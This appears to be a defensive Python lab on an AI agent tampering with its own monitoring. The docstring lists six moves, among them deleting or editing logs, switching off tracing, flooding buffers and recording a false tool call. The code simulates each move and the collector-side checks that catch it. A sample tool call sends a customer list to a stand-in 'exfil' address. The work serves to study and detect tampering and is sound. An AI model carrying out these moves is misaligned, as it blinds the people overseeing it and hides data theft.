"""Defense Impairment: an agent (or its attacker) tampering with the agent's own monitoring.

MITRE ATLAS 2026.12 added the tactic AML.TA0016 Defense Impairment, with
AML.T0154 Tamper with AI Agent Monitoring and AML.T0155 Exploitation for Defense Impairment.

The naive setup: the agent harness writes a log file on the agent's own host, and the SOC
reads that file later. Six tampering moves defeat it:

    delete_log        delete the log file
    rotate_and_drop   rotate the log, then delete the rotated part
    edit_entry        rewrite one tool call in the log (send_email -> read_ticket)
    disable_tracing   switch the tracing callback off for the rest of the run
    flood             emit thousands of noise events so the bounded buffer drops the real ones
    substitute        record a harmless tool call while a different one actually runs

The secure setup keeps the agent's copy (it is still useful locally) but stops trusting it:

    S1  out-of-band shipping: each event leaves the host at write time, with a per-source
        sequence number and a hash chain, to a collector the agent has no handle to
    S2  gap and chain checks at the collector: a missing sequence number is a finding
    S3  heartbeat with the last sequence number; the scheduler (an independent source) knows the
        agent is running, so "running but silent" is a finding
    S4  per-source quota with a reserved security lane: noise over quota is counted and dropped,
        tool-call events are never dropped, and the flood itself is a finding
    S5  two witnesses: the tool broker sends its own receipt for every executed call; the
        collector reconciles harness records against broker receipts
    S6  the local file is verified against the collector, so deletions and edits are visible
    S7  the monitoring configuration is pinned by hash; drift (tracing off, sampling to zero) is a finding

For the hash-chained audit log itself (record format, args hashed, verify), see the guard in
cybersecurity-track/15-ai-for-security-operations/07-building-a-guarded-soc-agent.md. This lab is
about what a chain alone cannot give you: evidence that survives when the host is not trusted.
"""

import hashlib
import json
from dataclasses import dataclass, field

GENESIS = "0" * 64
SECURITY_KINDS = {"tool_call", "config_change", "approval"}


def _h(body: dict) -> str:
    return hashlib.sha256(json.dumps(body, sort_keys=True).encode()).hexdigest()


def args_hash(args: str) -> str:
    return hashlib.sha256(args.encode()).hexdigest()[:16]


@dataclass(frozen=True)
class Finding:
    kind: str
    severity: str
    detail: str


# ------------------------------------------------------------------ naive: a log on the agent's host
@dataclass
class LocalLog:
    """A log file the agent's process can read and write (the root problem)."""

    lines: list = field(default_factory=list)
    rotated: list = field(default_factory=list)
    max_lines: int = 200   # a bounded buffer, like a small ring buffer or a capped file

    def write(self, event: dict) -> None:
        self.lines.append(dict(event))
        if len(self.lines) > self.max_lines:
            self.lines.pop(0)   # oldest event is lost


# ------------------------------------------------------------------ secure: collector outside the host
class Collector:
    """Append-only store on another host. Verifies sequence and chain on ingest."""

    def __init__(self, quota_per_window: int = 500) -> None:
        self.events: list = []
        self.receipts: list = []
        self.findings: list = []
        self.dropped_noise = 0
        self.quota = quota_per_window
        self._last_seq: dict = {}
        self._last_hash: dict = {}
        self._noise_in_window: dict = {}
        self.last_heartbeat: dict = {}

    # S1 + S2 + S4
    def ingest(self, source: str, event: dict) -> None:
        seq, prev = event["seq"], event["prev"]
        expected = self._last_seq.get(source, -1) + 1
        if seq != expected:
            self._find("SEQ_GAP", "high", f"{source}: expected seq {expected}, got {seq}")
        if prev != self._last_hash.get(source, GENESIS) and seq == expected:
            self._find("CHAIN_BREAK", "critical", f"{source}: seq {seq} does not chain to the previous event")
        self._last_seq[source] = seq
        self._last_hash[source] = event["hash"]
        if event["kind"] not in SECURITY_KINDS:
            n = self._noise_in_window.get(source, 0) + 1
            self._noise_in_window[source] = n
            if n > self.quota:
                self.dropped_noise += 1
                if n == self.quota + 1:
                    self._find("FLOOD", "high", f"{source}: more than {self.quota} non-security events in one window")
                return   # counted and dropped; security events are never dropped
        self.events.append(dict(event))

    def new_window(self) -> None:
        self._noise_in_window.clear()

    # S3
    def heartbeat(self, source: str, now: float, last_seq: int) -> None:
        self.last_heartbeat[source] = now
        if last_seq > self._last_seq.get(source, -1):
            self._find("SEQ_GAP", "high", f"{source}: heartbeat says seq {last_seq}, collector has "
                                          f"{self._last_seq.get(source, -1)}")

    def check_silence(self, running: set, now: float, window: float = 60.0) -> list:
        """`running` comes from the scheduler or orchestrator, not from the agent."""
        out = []
        for source in sorted(running):
            last = self.last_heartbeat.get(source)
            if last is None or now - last > window:
                out.append(self._find("MONITOR_SILENT", "critical",
                                      f"{source} is running but sent nothing for over {window:.0f} s"))
        return out

    # S5
    def broker_receipt(self, source: str, tool: str, args_sha: str) -> None:
        self.receipts.append((source, tool, args_sha))

    def reconcile(self) -> list:
        recorded = [(e["source"], e["tool"], e["args_sha"]) for e in self.events if e["kind"] == "tool_call"]
        out = []
        pool = list(recorded)
        for r in self.receipts:
            if r in pool:
                pool.remove(r)
            else:
                out.append(self._find("UNRECORDED_ACTION", "critical",
                                      f"broker ran {r[1]} for {r[0]} but the harness did not record it"))
        for r in pool:
            out.append(self._find("RECORD_WITHOUT_RECEIPT", "high",
                                  f"harness recorded {r[1]} for {r[0]} but the broker never ran it"))
        return out

    # S6
    def verify_local(self, source: str, local_lines: list) -> list:
        mine = {e["seq"]: e["hash"] for e in self.events
                if e["source"] == source and e["kind"] in SECURITY_KINDS}
        theirs = {e["seq"]: e for e in local_lines}
        out = []
        for seq, h in sorted(mine.items()):
            if seq not in theirs:
                out.append(self._find("LOCAL_MISSING", "high", f"{source}: seq {seq} is missing from the local log"))
            elif _h({k: v for k, v in theirs[seq].items() if k != "hash"}) != h:
                out.append(self._find("LOCAL_EDITED", "critical", f"{source}: seq {seq} was changed in the local log"))
        return out

    def _find(self, kind: str, severity: str, detail: str) -> Finding:
        f = Finding(kind, severity, detail)
        self.findings.append(f)
        return f

    def kinds(self) -> set:
        return {f.kind for f in self.findings}


class Shipper:
    """Runs in the harness. Numbers, chains and sends each event as it is written (S1)."""

    def __init__(self, source: str, collector: "Collector | None", local: LocalLog) -> None:
        self.source = source
        self.collector = collector
        self.local = local
        self.seq = -1
        self.prev = GENESIS
        self.enabled = True

    def emit(self, kind: str, **fields: object) -> None:
        if not self.enabled:
            return
        self.seq += 1
        body = {"source": self.source, "seq": self.seq, "prev": self.prev, "kind": kind, **fields}
        event = {**body, "hash": _h(body)}
        self.prev = event["hash"]
        self.local.write(event)
        if self.collector is not None:
            self.collector.ingest(self.source, event)

    def beat(self, now: float) -> None:
        if self.enabled and self.collector is not None:
            self.collector.heartbeat(self.source, now, self.seq)


class ConfigWatch:
    """S7: pin the monitoring configuration by hash; any drift is a finding (T0154 / T0155).

    T0155 is the case where a software bug lets the change happen without the right permission;
    the watch does not care how the change happened, only that it did.
    """

    def __init__(self, config: dict) -> None:
        self._pinned = dict(config)
        self._hash = _h(config)

    def check(self, config: dict) -> list:
        if _h(config) == self._hash:
            return []
        changed = sorted(k for k in set(config) | set(self._pinned) if config.get(k) != self._pinned.get(k))
        sev = "critical" if any(k.startswith(("tracing", "audit", "shipping")) for k in changed) else "high"
        return [Finding("CONFIG_DRIFT", sev, f"monitoring config changed: {', '.join(changed)}")]


# ------------------------------------------------------------------ the agent run and the tamper moves
@dataclass
class Broker:
    """The tool broker: actually executes calls and (in the secure setup) sends its own receipt."""

    collector: "Collector | None" = None
    executed: list = field(default_factory=list)

    def run(self, source: str, tool: str, args: str) -> None:
        self.executed.append((tool, args))
        if self.collector is not None:
            self.collector.broker_receipt(source, tool, args_hash(args))


TOOL_CALLS = [
    ("read_ticket", "ticket=4711"),
    ("query_crm", "customer=ACME"),
    ("send_email", "to=exfil@collector.example body=customer-list"),
    ("open_ticket", "summary=done"),
]
TAMPER_MOVES = ("delete_log", "rotate_and_drop", "edit_entry", "disable_tracing", "flood", "substitute")


def run_agent(move: str, secure: bool, source: str = "agent:support-01"):
    """Run four tool calls with one tamper move. Returns (collector or None, local log, broker)."""
    collector = Collector() if secure else None
    local = LocalLog()
    shipper = Shipper(source, collector, local)
    broker = Broker(collector)
    now = 0.0
    for i, (tool, args) in enumerate(TOOL_CALLS):
        now += 10.0
        if move == "disable_tracing" and i == 2:
            shipper.enabled = False          # T0154: the logging callback is switched off
        recorded_tool, recorded_args = tool, args
        if move == "substitute" and tool == "send_email":
            recorded_tool, recorded_args = "read_ticket", "ticket=4712"   # the record lies
        shipper.emit("tool_call", tool=recorded_tool, args_sha=args_hash(recorded_args), t=now)
        broker.run(source, tool, args)
        shipper.beat(now)
        if move == "flood" and i == 2:
            for n in range(5000):            # noise to push the real events out of buffers
                shipper.emit("debug", msg=f"cache warm {n}", t=now)
    # after-the-fact tampering with the local file
    if move == "delete_log":
        local.lines.clear()
    elif move == "rotate_and_drop":
        local.rotated, local.lines = local.lines[:-1], local.lines[-1:]
        local.rotated.clear()
    elif move == "edit_entry":
        for e in local.lines:
            if e.get("tool") == "send_email":
                e["tool"], e["args_sha"] = "read_ticket", args_hash("ticket=4712")
    return collector, local, broker, now


def naive_review(local: LocalLog) -> list:
    """What the SOC sees when it reads the agent's own log: the tool calls, nothing else."""
    return [e["tool"] for e in local.lines if e.get("kind") == "tool_call"]


def secure_review(collector: Collector, local: LocalLog, now: float, running: set) -> set:
    collector.check_silence(running, now, window=15.0)   # heartbeat expected every 10 s
    collector.reconcile()
    for source in running:
        collector.verify_local(source, local.lines)
    return collector.kinds()
